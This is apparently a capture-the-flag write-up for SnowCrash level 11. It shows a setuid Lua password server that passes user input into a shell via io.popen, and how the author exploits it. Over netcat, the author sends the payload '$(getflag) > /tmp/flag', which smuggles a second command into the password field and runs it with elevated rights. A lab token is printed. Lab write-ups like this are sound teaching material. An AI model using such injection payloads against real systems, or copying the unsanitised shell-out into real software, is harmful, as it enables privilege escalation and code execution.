# Level11
```c
level11@SnowCrash:~$ ls -la
total 16
dr-xr-x---+ 1 level11 level11  120 Mar  5  2016 .
d--x--x--x  1 root    users    340 Aug 30  2015 ..
-r-x------  1 level11 level11  220 Apr  3  2012 .bash_logout
-r-x------  1 level11 level11 3518 Aug 30  2015 .bashrc
-rwsr-sr-x  1 flag11  level11  668 Mar  5  2016 level11.lua
-r-x------  1 level11 level11  675 Apr  3  2012 .profile
```
We try to execute the script 'level11.lua':
```
level11@SnowCrash:~$ ./level11.lua 
lua: ./level11.lua:3: address already in use
stack traceback:
	[C]: in function 'assert'
	./level11.lua:3: in main chunk
	[C]: ?
```
We try to cat next:
```
level11@SnowCrash:~$ cat level11.lua 
#!/usr/bin/env lua
local socket = require("socket")
local server = assert(socket.bind("127.0.0.1", 5151))

function hash(pass)
  prog = io.popen("echo "..pass.." | sha1sum", "r")
  data = prog:read("*all")
  prog:close()

  data = string.sub(data, 1, 40)

  return data
end


while 1 do
  local client = server:accept()
  client:send("Password: ")
  client:settimeout(60)
  local l, err = client:receive()
  if not err then
      print("trying " .. l)
      local h = hash(l)

      if h ~= "f05d1d066fb246efe0c6f7d095f909a7a0cf34a0" then
          client:send("Erf nope..\n");
      else
          client:send("Gz you dumb*\n")
      end

  end

  client:close()
end
```
We can see that the server run on localhost on port 5151 so we try to connect with ```netcat```:
```
level11@SnowCrash:~$ nc localhost 5151
Password: 
```
Now we've got the prompt for writing the password. So by reading the scriipt, we can see that the function hash takes as argument our input, and will perform this command:
```
echo "..pass.." | sha1sum", "r"
```
so our input will be print but redirect in the pipe. So we need to redirect the output in a file, so we just do a simple command substitution :
```
level11@SnowCrash:~$ nc localhost 5151
Password: $(getflag) > /tmp/flag
Erf nope..
level11@SnowCrash:~$ cat /tmp/flag
Check flag.Here is your token : fa6v5ateaw21peobuub8ipe6s
```